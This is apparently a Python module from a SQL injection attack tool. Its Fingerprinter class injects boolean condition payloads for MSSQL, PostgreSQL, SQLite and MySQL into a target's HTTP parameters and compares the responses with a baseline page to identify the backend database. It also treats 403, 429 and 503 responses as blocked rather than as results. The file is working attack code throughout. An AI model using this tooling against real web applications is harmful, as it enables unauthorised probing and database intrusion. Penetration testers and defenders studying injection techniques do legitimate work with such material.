# develope by frog — v1.2: context-aware condition checks, specific DBMS
# first (MSSQL before MySQL: both have @@version), status-aware.
import asyncio

from .context import InjectionContext
from .injector import unpack
from .utils import similarity

# condition expression that is true only on that DBMS, most specific first
CHECKS = [
    ("MSSQL", "@@version LIKE '%Microsoft%'"),
    ("PostgreSQL", "version() LIKE '%PostgreSQL%'"),
    ("SQLite", "sqlite_version() IS NOT NULL"),
    ("MySQL", "@@version IS NOT NULL"),  # MySQL 5.7 / 8.x / MariaDB
]


class Fingerprinter:
    def __init__(self, engine, injector, baseline_text, context=None):
        self.engine = engine
        self.injector = injector
        self.baseline = baseline_text
        self.context = context or InjectionContext("single_quote")
        self.dbms = None

    async def _test(self, param, where, condition):
        getter = getattr(self.injector, "original", None)
        original = getter(param, where) if getter else ""
        payload = self.context.condition(original, condition)
        url, data, headers = unpack(self.injector.inject(param, payload, where))
        status, text, _ = await self.engine.request(url, data=data, headers=headers)
        if status in (403, 429, 503):
            return ""  # blocked page proves nothing about the DBMS
        return text

    async def fingerprint(self, param: str, where: str) -> str | None:
        results = await asyncio.gather(
            *[self._test(param, where, cond) for _, cond in CHECKS])
        scored = [(similarity(text, self.baseline), -i, dbms)
                  for i, ((dbms, _), text) in enumerate(zip(CHECKS, results)) if text]
        if scored:
            score, _, dbms = max(scored)  # ties -> most specific check wins
            if score >= 0.95:
                self.dbms = dbms
                return dbms
        return None
